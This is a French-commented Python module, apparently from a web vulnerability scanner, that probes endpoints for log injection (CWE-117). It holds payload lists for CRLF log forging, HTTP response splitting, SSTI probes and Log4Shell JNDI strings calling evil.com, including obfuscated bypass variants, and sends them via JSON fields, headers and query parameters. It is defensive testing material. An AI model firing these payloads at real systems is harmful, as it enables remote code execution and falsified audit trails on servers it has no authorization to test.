"""
log_injection_tester.py — Détection de l'Injection dans les Logs
CWE-117: Improper Output Neutralization for Logs

L'injection de logs (Log Injection / Log Forging) permet à un attaquant
d'insérer de fausses entrées dans les fichiers de logs via des paramètres
non sanitisés contenant des sauts de ligne (\n, \r\n) ou d'autres caractères.

Conséquences :
  - Falsifier les pistes d'audit (faire croire qu'une action a eu lieu)
  - Cacher sa trace en ajoutant du bruit dans les logs
  - Exploiter des parseurs de logs vulnérables (ex: Log4Shell CVE-2021-44228)
  - XSS dans les interfaces de visualisation de logs (Kibana, Graylog)

Vecteurs testés :
  1. Injection CRLF dans les champs de login (username, email)
  2. Injection CRLF dans les headers HTTP (User-Agent, X-Forwarded-For)
  3. Injection CRLF dans les query parameters
  4. Injection de template JNDI (Log4Shell pattern)
  5. Injection de caractères de contrôle (null byte, unicode)
  6. Injection via JSON body avec champs non sanitisés
  7. Vérification de l'encodage des logs exposés
"""

from __future__ import annotations

import json
import time
import urllib.parse
from typing import Optional

from core.base_module import BaseModule
from core.http_client import HttpClient
from core.result_models import Finding, Severity


class LogInjectionTester(BaseModule):

    NAME        = "log_injection_tester"
    DESCRIPTION = "Détecte les injections dans les fichiers de logs — CWE-117"
    CWE_ID      = "CWE-117"
    VERSION     = "1.0.0"

    _REMEDIATION = (
        "Encoder tous les caractères spéciaux dans les logs avant écriture : "
        "remplacer \\n par \\\\n, \\r par \\\\r, \\t par \\\\t. "
        "Utiliser une bibliothèque de logging structuré (JSON logs) qui encode automatiquement. "
        "Valider et sanitiser tous les inputs utilisateur avant de les inclure dans les logs. "
        "Ne jamais loguer directement des inputs non contrôlés. "
        "Référence : OWASP Logging Cheat Sheet, CWE-117."
    )

    _REMEDIATION_LOG4SHELL = (
        "Mettre à jour Log4j vers la version 2.17.1+ immédiatement. "
        "Désactiver les lookups JNDI si l'update n'est pas possible : "
        "ajouter -Dlog4j2.formatMsgNoLookups=true aux JVM args. "
        "Filtrer les inputs contenant '${jndi:' côté WAF. "
        "Référence : CVE-2021-44228, Apache Log4j Security."
    )

    # Payloads d'injection organisés par catégorie
    _CRLF_PAYLOADS = [
        ("\n[CRITICAL] Fake admin login: admin@evil.com",            "newline_lf"),
        ("\r\n[ERROR] System hacked by attacker",                    "crlf"),
        ("%0a[INFO] Injected log entry via URL encoding",            "url_encoded_lf"),
        ("%0d%0a[WARN] CRLF injection via double URL encoding",      "double_url_crlf"),
        ("%250a[DEBUG] Double encoded newline injection",             "double_encoded_lf"),
        ("\n[2024-01-01 00:00:00] [INFO] admin logged in from 127.0.0.1", "fake_timestamp_entry"),
        ("\n[FATAL] Database password: postgres://admin:P@ssw0rd@db", "sensitive_data_injection"),
        ("\r\n\r\nHTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n<h1>Injected</h1>",
         "http_response_splitting"),
    ]

    _LOG4J_PAYLOADS = [
        ("${jndi:ldap://evil.com/exploit}",           "log4shell_ldap"),
        ("${jndi:rmi://evil.com/exploit}",            "log4shell_rmi"),
        ("${jndi:dns://evil.com/exploit}",            "log4shell_dns"),
        ("${${lower:j}ndi:${lower:l}dap://evil.com/}", "log4shell_obfuscated"),
        ("${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://evil.com/a}",
         "log4shell_bypass"),
        ("${jndi:ldap://127.0.0.1:1389/exploit}",    "log4shell_localhost"),
    ]

    _TEMPLATE_PAYLOADS = [
        ("{{7*7}}",          "ssti_jinja2"),
        ("<%= 7*7 %>",       "ssti_erb"),
        ("${7*7}",           "ssti_freemarker"),
        ("#{7*7}",           "ssti_thymeleaf"),
        ("*{7*7}",           "ssti_thymeleaf2"),
    ]

    _CONTROL_CHAR_PAYLOADS = [
        ("\x00[NULL]",       "null_byte"),
        ("\x08[BS]",         "backspace"),
        ("\x1b[31m[ANSI]",   "ansi_escape_red"),
        ("\x1b[2J",          "ansi_clear_screen"),
        ("\\u0000[UNICODE]", "unicode_null"),
    ]

    def run(self) -> list[Finding]:
        findings: list[Finding] = []

        token = self._get_token()

        # ── Phase 1 : Injection CRLF dans les champs JSON ──
        self.log.start(phase="crlf_json_body")
        findings.extend(self._test_crlf_in_json_body())

        # ── Phase 2 : Injection CRLF dans les headers HTTP ─
        self.log.start(phase="crlf_http_headers")
        findings.extend(self._test_crlf_in_headers(token))

        # ── Phase 3 : Injection CRLF dans les query params ─
        self.log.start(phase="crlf_query_params")
        findings.extend(self._test_crlf_in_query_params(token))

        # ── Phase 4 : Patterns Log4Shell (JNDI) ────────────
        self.log.start(phase="log4shell_patterns")
        findings.extend(self._test_log4shell_patterns())

        # ── Phase 5 : Template injection dans les logs ──────
        self.log.start(phase="template_injection")
        findings.extend(self._test_template_injection_in_logs(token))

        # ── Phase 6 : Caractères de contrôle ───────────────
        self.log.start(phase="control_characters")
        findings.extend(self._test_control_characters(token))

        # ── Phase 7 : Vérifier l'encodage des logs exposés ─
        self.log.start(phase="exposed_logs_encoding")
        findings.extend(self._check_exposed_logs_encoding(token))

        return findings

    def _get_token(self) -> Optional[str]:
        for cred in self.config.scan.default_credentials:
            t = self.login_user(cred["username"], cred["password"])
            if t:
                return t
        return None

    # ─────────────────────────────────────────────────────────
    # PHASE 1 : CRLF dans le corps JSON
    # ─────────────────────────────────────────────────────────

    def _test_crlf_in_json_body(self) -> list[Finding]:
        """
        Injecte des payloads CRLF dans les champs de requête JSON.
        Si le serveur logue les inputs directement, les logs seront falsifiés.
        """
        findings: list[Finding] = []
        client = self.get_client()
        endpoints = self.config.modules.log_injection_endpoints

        for i, endpoint in enumerate(endpoints):
            self.report_progress(i, len(endpoints), f"CRLF JSON: {endpoint}")

            for payload, payload_name in self._CRLF_PAYLOADS[:4]:
                # Injecter dans le champ username (souvent loggé)
                test_bodies = [
                    {"username": f"alice{payload}", "password": "wrongpass"},
                    {"email":    f"test{payload}@test.com", "password": "wrongpass"},
                    {"query":    f"search{payload}term"},
                    {"message":  f"feedback{payload}message"},
                    {"name":     f"user{payload}name"},
                ]

                for body in test_bodies:
                    resp = client.post(endpoint, json=body)
                    if resp is None:
                        continue

                    # Analyser si les logs exposés contiennent le payload
                    log_check = self._check_if_injected_in_response(resp, payload)

                    if log_check or resp.status_code == 500:
                        finding = self._build_crlf_finding(
                            endpoint, payload, payload_name, body,
                            resp, client, "JSON body"
                        )
                        if finding:
                            findings.append(finding)
                            break

        return findings

    # ─────────────────────────────────────────────────────────
    # PHASE 2 : CRLF dans les headers HTTP
    # ─────────────────────────────────────────────────────────

    def _test_crlf_in_headers(self, token: Optional[str]) -> list[Finding]:
        """
        Injecte des payloads CRLF dans les headers HTTP fréquemment loggés :
        User-Agent, X-Forwarded-For, Referer, X-Real-IP.
        """
        findings: list[Finding] = []
        client = self.get_client(token=token)
        endpoints = self.config.modules.log_injection_endpoints[:3]

        # Headers fréquemment loggés par les serveurs web/applications
        injectable_headers = [
            "User-Agent",
            "X-Forwarded-For",
            "X-Real-IP",
            "Referer",
            "X-Custom-Header",
            "Origin",
        ]

        for header_name in injectable_headers:
            for payload, payload_name in self._CRLF_PAYLOADS[:3]:
                self.report_progress(0, 1, f"Header injection: {header_name}")

                for endpoint in endpoints:
                    resp = client.get(
                        endpoint,
                        extra_headers={header_name: f"legitimate{payload}"},
                    )

                    if resp is None:
                        continue

                    # 500 avec injection CRLF = serveur parse le header et crash
                    if resp.status_code == 500:
                        findings.append(Finding(
                            module_name=self.NAME,
                            severity=Severity.HIGH,
                            title=f"Injection CRLF dans header '{header_name}' → erreur 500 sur {endpoint}",
                            description=(
                                f"L'injection CRLF dans le header '{header_name}' cause "
                                f"une erreur 500 sur {endpoint}. "
                                f"Le serveur semble traiter ou loguer le header sans sanitisation, "
                                f"provoquant un crash du parser de logs."
                            ),
                            endpoint=endpoint,
                            method="GET",
                            parameter=header_name,
                            evidence=(
                                f"Header: {header_name}: legitimate\\n[CRITICAL] Fake entry\n"
                                f"Réponse: HTTP 500\n"
                                f"Réponse body: {resp.text[:200]}"
                            ),
                            request_sample=(
                                f"GET {self.url(endpoint)} HTTP/1.1\n"
                                f"{header_name}: legitimate\\n[CRITICAL] Fake entry"
                            ),
                            remediation=self._REMEDIATION,
                            cwe_id=self.CWE_ID,
                            cvss_score=6.5,
                            extra={"header": header_name, "payload_type": payload_name}
                        ))
                        break

                    # Vérifier si le payload est reflété dans la réponse
                    if self._check_if_injected_in_response(resp, payload):
                        findings.append(Finding(
                            module_name=self.NAME,
                            severity=Severity.MEDIUM,
                            title=f"Payload CRLF reflété depuis header '{header_name}'",
                            description=(
                                f"Le payload CRLF injecté dans le header '{header_name}' "
                                f"est reflété dans la réponse de {endpoint}. "
                                f"Si ce champ est loggé, les logs peuvent être forgés."
                            ),
                            endpoint=endpoint,
                            method="GET",
                            parameter=header_name,
                            evidence=f"Header {header_name} avec payload CRLF reflété dans la réponse",
                            remediation=self._REMEDIATION,
                            cwe_id=self.CWE_ID,
                            cvss_score=5.3,
                            extra={"header": header_name, "payload": payload[:50]}
                        ))

        return findings

    # ─────────────────────────────────────────────────────────
    # PHASE 3 : CRLF dans les query parameters
    # ─────────────────────────────────────────────────────────

    def _test_crlf_in_query_params(self, token: Optional[str]) -> list[Finding]:
        """
        Injecte des payloads CRLF dans les paramètres d'URL.
        Les URLs sont souvent loggées intégralement dans les access logs.
        """
        findings: list[Finding] = []
        client = self.get_client(token=token)

        # Endpoints avec paramètres de recherche/filtre
        test_cases = [
            ("/api/search",        "q"),
            ("/api/users",         "filter"),
            ("/api/logs",          "level"),
            ("/api/products",      "category"),
            ("/api/transactions",  "status"),
        ]

        for endpoint, param_name in test_cases:
            for payload, payload_name in self._CRLF_PAYLOADS[:3]:
                self.report_progress(0, 1, f"Query param CRLF: {endpoint}?{param_name}")

                # Encoder différemment
                encoded_variants = [
                    payload,
                    urllib.parse.quote(payload),
                    urllib.parse.quote(payload, safe=""),
                ]

                for variant in encoded_variants:
                    resp = client.get(endpoint, params={param_name: f"value{variant}"})

                    if resp is None:
                        continue

                    if self._check_if_injected_in_response(resp, payload):
                        findings.append(Finding(
                            module_name=self.NAME,
                            severity=Severity.HIGH,
                            title=f"Injection CRLF dans query param '{param_name}' de {endpoint}",
                            description=(
                                f"Le paramètre '{param_name}' de {endpoint} est vulnérable "
                                f"à l'injection CRLF. Les URLs sont souvent loggées intégralement "
                                f"dans les access logs du serveur web, permettant de forger "
                                f"des entrées de log arbitraires."
                            ),
                            endpoint=endpoint,
                            method="GET",
                            parameter=param_name,
                            evidence=(
                                f"URL: {endpoint}?{param_name}=value{payload[:30]}...\n"
                                f"Payload reflété dans la réponse: OUI"
                            ),
                            request_sample=f"GET {self.url(endpoint)}?{param_name}=value{payload}",
                            remediation=self._REMEDIATION,
                            cwe_id=self.CWE_ID,
                            cvss_score=6.1,
                            extra={"param": param_name, "payload_type": payload_name}
                        ))
                        break

        return findings

    # ─────────────────────────────────────────────────────────
    # PHASE 4 : Log4Shell (CVE-2021-44228)
    # ─────────────────────────────────────────────────────────

    def _test_log4shell_patterns(self) -> list[Finding]:
        """
        Envoie des payloads Log4Shell dans tous les champs courants.
        Détecte si l'application est potentiellement vulnérable à CVE-2021-44228.
        NOTE : On envoie uniquement vers notre propre serveur (lab isolé).
        """
        findings: list[Finding] = []
        client = self.get_client()
        endpoints = self.config.modules.log_injection_endpoints

        # Remplacer l'IP externe par localhost (lab isolé — jamais vers internet)
        safe_payloads = [
            (p.replace("evil.com", "127.0.0.1:9999"), name)
            for p, name in self._LOG4J_PAYLOADS
        ]

        for i, endpoint in enumerate(endpoints):
            self.report_progress(i, len(endpoints), f"Log4Shell: {endpoint}")

            for payload, payload_name in safe_payloads[:3]:
                # Injecter dans tous les champs possibles
                test_cases = [
                    # Champs JSON
                    ({"username": payload, "password": "test"}, "POST", None),
                    # Headers (Log4j logue souvent User-Agent)
                    (None, "GET", {"User-Agent": payload}),
                    (None, "GET", {"X-Api-Version": payload}),
                    (None, "GET", {"X-Forwarded-For": payload}),
                ]

                for body, method, headers in test_cases:
                    t_start = time.perf_counter()

                    if method == "POST":
                        resp = client.post(endpoint, json=body)
                    else:
                        resp = client.get(endpoint, extra_headers=headers)

                    t_elapsed = time.perf_counter() - t_start

                    if resp is None:
                        continue

                    # Détection heuristique :
                    # 1. Erreur 500 (exception non catchée lors du lookup JNDI)
                    # 2. Délai anormal (lookup DNS/LDAP qui timeout)
                    # 3. Réponse contenant des stack traces Java

                    java_indicators = [
                        "java.lang", "javax.", "com.sun.", "org.apache",
                        "ClassLoader", "NamingException", "jndi",
                        "ldap://", "rmi://", "StackTrace"
                    ]
                    resp_lower = resp.text.lower()
                    java_found = [ind for ind in java_indicators if ind.lower() in resp_lower]

                    if resp.status_code == 500 and java_found:
                        findings.append(Finding(
                            module_name=self.NAME,
                            severity=Severity.CRITICAL,
                            title=f"Pattern Log4Shell détecté — erreur Java sur {endpoint}",
                            description=(
                                f"L'envoi d'un payload de type Log4Shell ('{payload[:50]}') "
                                f"vers {endpoint} provoque une erreur 500 avec des indicateurs "
                                f"Java dans la réponse: {java_found}. "
                                f"L'application peut être vulnérable à CVE-2021-44228 (Log4Shell). "
                                f"Un attaquant peut utiliser JNDI pour charger du code distant "
                                f"et obtenir une exécution de code arbitraire (RCE)."
                            ),
                            endpoint=endpoint,
                            method=method,
                            parameter=list(body.keys())[0] if body else list(headers.keys())[0],
                            evidence=(
                                f"Payload: {payload}\n"
                                f"Réponse: HTTP {resp.status_code}\n"
                                f"Indicateurs Java: {java_found}\n"
                                f"Extrait: {resp.text[:300]}"
                            ),
                            request_sample=(
                                f"{method} {self.url(endpoint)}\n"
                                f"Payload Log4Shell: {payload}"
                            ),
                            response_sample=client.format_response(resp),
                            remediation=self._REMEDIATION_LOG4SHELL,
                            cwe_id="CWE-400",
                            cvss_score=10.0,
                            extra={
                                "payload_type": payload_name,
                                "java_indicators": java_found,
                                "cve": "CVE-2021-44228"
                            }
                        ))
                        break

                    # Délai > 3s = possible lookup réseau (DNS/LDAP)
                    elif t_elapsed > 3.0:
                        findings.append(Finding(
                            module_name=self.NAME,
                            severity=Severity.HIGH,
                            title=f"Délai suspect avec payload Log4Shell sur {endpoint} ({t_elapsed:.1f}s)",
                            description=(
                                f"L'endpoint {endpoint} répond après {t_elapsed:.1f}s "
                                f"avec le payload Log4Shell '{payload[:50]}'. "
                                f"Ce délai peut indiquer une tentative de lookup JNDI/DNS "
                                f"vers l'IP 127.0.0.1:9999 (notre serveur de test)."
                            ),
                            endpoint=endpoint,
                            method=method,
                            evidence=f"Payload: {payload}\nDélai: {t_elapsed:.2f}s (normal: <0.5s)",
                            remediation=self._REMEDIATION_LOG4SHELL,
                            cwe_id="CWE-400",
                            cvss_score=8.5,
                            extra={"payload_type": payload_name, "delay_seconds": t_elapsed}
                        ))

        return findings

    # ─────────────────────────────────────────────────────────
    # PHASE 5 : Template injection dans les logs
    # ─────────────────────────────────────────────────────────

    def _test_template_injection_in_logs(self, token: Optional[str]) -> list[Finding]:
        """
        Certaines interfaces de visualisation de logs (Kibana dashboards,
        Graylog, Splunk) peuvent interpréter des templates.
        Teste si les champs sont reflétés sans encodage.
        """
        findings: list[Finding] = []
        client = self.get_client(token=token)
        endpoints = self.config.modules.log_injection_endpoints[:3]

        for endpoint in endpoints:
            for payload, payload_name in self._TEMPLATE_PAYLOADS:
                self.report_progress(0, 1, f"Template in logs: {endpoint}")

                # Envoyer le payload dans des champs fréquemment loggés
                resp = client.post(endpoint, json={
                    "username": payload,
                    "message":  payload,
                    "query":    payload,
                })

                if resp is None:
                    continue

                # Si le résultat est "49" (7*7) = template interprété
                if "49" in resp.text and payload in ("{{7*7}}", "${7*7}", "<%= 7*7 %>"):
                    findings.append(Finding(
                        module_name=self.NAME,
                        severity=Severity.CRITICAL,
                        title=f"Template injection dans les logs — {payload_name} interprété",
                        description=(
                            f"Le payload '{payload}' a été interprété (résultat '49' trouvé). "
                            f"L'interface de logs ou le système de logging interprète "
                            f"des expressions template, permettant potentiellement "
                            f"une exécution de code côté serveur (SSTI → RCE)."
                        ),
                        endpoint=endpoint,
                        method="POST",
                        evidence=f"Payload: {payload} → '49' dans la réponse",
                        response_sample=resp.text[:300],
                        remediation=(
                            "Encoder les caractères de template ({, }, $, %, #) dans les logs. "
                            "Utiliser des logs structurés JSON plutôt que des templates string. "
                            "Désactiver l'interprétation de templates dans l'interface de logs."
                        ),
                        cwe_id=self.CWE_ID,
                        cvss_score=9.8,
                        extra={"payload": payload, "engine": payload_name}
                    ))
                    break

        return findings

    # ─────────────────────────────────────────────────────────
    # PHASE 6 : Caractères de contrôle
    # ─────────────────────────────────────────────────────────

    def _test_control_characters(self, token: Optional[str]) -> list[Finding]:
        """
        Injecte des caractères de contrôle qui peuvent corrompre les fichiers
        de logs ou tromper les parseurs de logs (null byte, ANSI escapes, etc.).
        """
        findings: list[Finding] = []
        client = self.get_client(token=token)

        for payload, payload_name in self._CONTROL_CHAR_PAYLOADS:
            resp = client.post(
                "/api/auth/login",
                json={"username": f"alice{payload}", "password": "test"},
            )

            if resp is None:
                continue

            if resp.status_code == 500:
                findings.append(Finding(
                    module_name=self.NAME,
                    severity=Severity.MEDIUM,
                    title=f"Caractère de contrôle '{payload_name}' cause une erreur 500",
                    description=(
                        f"L'injection du caractère de contrôle '{payload_name}' "
                        f"({repr(payload[:10])}) dans le champ username provoque "
                        f"une erreur 500. Le serveur ne gère pas correctement "
                        f"ces caractères dans les logs, pouvant corrompre les fichiers de log."
                    ),
                    endpoint="/api/auth/login",
                    method="POST",
                    parameter="username",
                    evidence=f"Payload: {repr(payload)} → HTTP 500",
                    remediation=(
                        "Filtrer les caractères de contrôle (\\x00-\\x1f) des inputs avant logging. "
                        "Utiliser des logs JSON structurés qui encodent automatiquement ces caractères."
                    ),
                    cwe_id=self.CWE_ID,
                    cvss_score=4.3,
                    extra={"char_type": payload_name, "char_repr": repr(payload[:5])}
                ))

        return findings

    # ─────────────────────────────────────────────────────────
    # PHASE 7 : Vérifier l'encodage des logs exposés
    # ─────────────────────────────────────────────────────────

    def _check_exposed_logs_encoding(self, token: Optional[str]) -> list[Finding]:
        """
        Si des logs sont exposés via un endpoint HTTP, vérifier que
        les entrées précédemment injectées sont correctement encodées.
        """
        findings: list[Finding] = []
        client = self.get_client(token=token)
        log_endpoints = self.config.modules.sensitive_log_endpoints

        for endpoint in log_endpoints:
            resp = client.get(endpoint)
            if resp is None or resp.status_code != 200:
                continue

            content = resp.text

            # Chercher des patterns suspects (injection réussie)
            injection_indicators = [
                "[CRITICAL] Fake",
                "[ERROR] System hacked",
                "[FATAL] Database password",
                "${jndi:",
                "{{7*7}}",
                "\r\n",
            ]

            found = [ind for ind in injection_indicators if ind in content]

            if found:
                findings.append(Finding(
                    module_name=self.NAME,
                    severity=Severity.CRITICAL,
                    title=f"Logs exposés contiennent des entrées injectées : {endpoint}",
                    description=(
                        f"L'endpoint {endpoint} expose des logs qui contiennent "
                        f"des entrées injectées lors des tests précédents : {found[:3]}. "
                        f"Cela confirme que l'application ne sanitise pas les inputs "
                        f"avant de les loguer, et que les logs sont accessibles."
                    ),
                    endpoint=endpoint,
                    method="GET",
                    evidence=(
                        f"Indicateurs d'injection trouvés dans les logs: {found}\n"
                        f"Extrait: {content[:500]}"
                    ),
                    remediation=(
                        "Encoder tous les inputs utilisateur avant de les loguer. "
                        "Protéger les endpoints de logs par authentification. "
                        "Mettre en place une intégrité des logs (HMAC, append-only)."
                    ),
                    cwe_id=self.CWE_ID,
                    cvss_score=8.8,
                    extra={"found_indicators": found}
                ))

            # Vérifier si des caractères CRLF non encodés sont présents
            elif "\r\n" in content and "HTTP" not in content[:50]:
                findings.append(Finding(
                    module_name=self.NAME,
                    severity=Severity.MEDIUM,
                    title=f"Logs exposés contiennent des CRLF non encodés : {endpoint}",
                    description=(
                        f"Les logs exposés via {endpoint} contiennent des séquences "
                        f"CRLF (\\r\\n) non encodées. Cela peut indiquer une injection "
                        f"réussie ou un encodage insuffisant."
                    ),
                    endpoint=endpoint,
                    method="GET",
                    evidence="CRLF non encodés détectés dans le contenu des logs",
                    remediation=self._REMEDIATION,
                    cwe_id=self.CWE_ID,
                    cvss_score=5.3,
                ))

        return findings

    # ─────────────────────────────────────────────────────────
    # HELPERS
    # ─────────────────────────────────────────────────────────

    def _check_if_injected_in_response(self, resp, payload: str) -> bool:
        """Vérifie si le payload d'injection est reflété dans la réponse."""
        payload_indicators = [
            "[CRITICAL]", "[ERROR] System hacked", "[FATAL]",
            "Fake admin login", "Database password", "Injected log entry",
        ]
        return any(ind in resp.text for ind in payload_indicators)

    def _build_crlf_finding(
        self, endpoint, payload, payload_name, body, resp, client, injection_point
    ) -> Optional[Finding]:
        """Construit un Finding pour une injection CRLF confirmée."""
        return Finding(
            module_name=self.NAME,
            severity=Severity.HIGH,
            title=f"Injection CRLF dans {injection_point} — {endpoint}",
            description=(
                f"Le payload CRLF '{payload_name}' injecté via {injection_point} "
                f"sur {endpoint} semble être loggé sans sanitisation. "
                f"Un attaquant peut forger des entrées de log arbitraires, "
                f"falsifier les pistes d'audit et cacher ses traces."
            ),
            endpoint=endpoint,
            method="POST",
            parameter=list(body.keys())[0] if body else injection_point,
            evidence=(
                f"Payload injecté: {repr(payload[:50])}\n"
                f"Via: {injection_point}\n"
                f"Réponse: HTTP {resp.status_code}"
            ),
            request_sample=(
                f"POST {self.url(endpoint)} HTTP/1.1\n"
                f"Content-Type: application/json\n\n"
                f"{json.dumps(body, indent=2)[:200]}"
            ),
            response_sample=client.format_response(resp),
            remediation=self._REMEDIATION,
            cwe_id=self.CWE_ID,
            cvss_score=6.5,
            extra={"payload_type": payload_name, "injection_point": injection_point}
        )
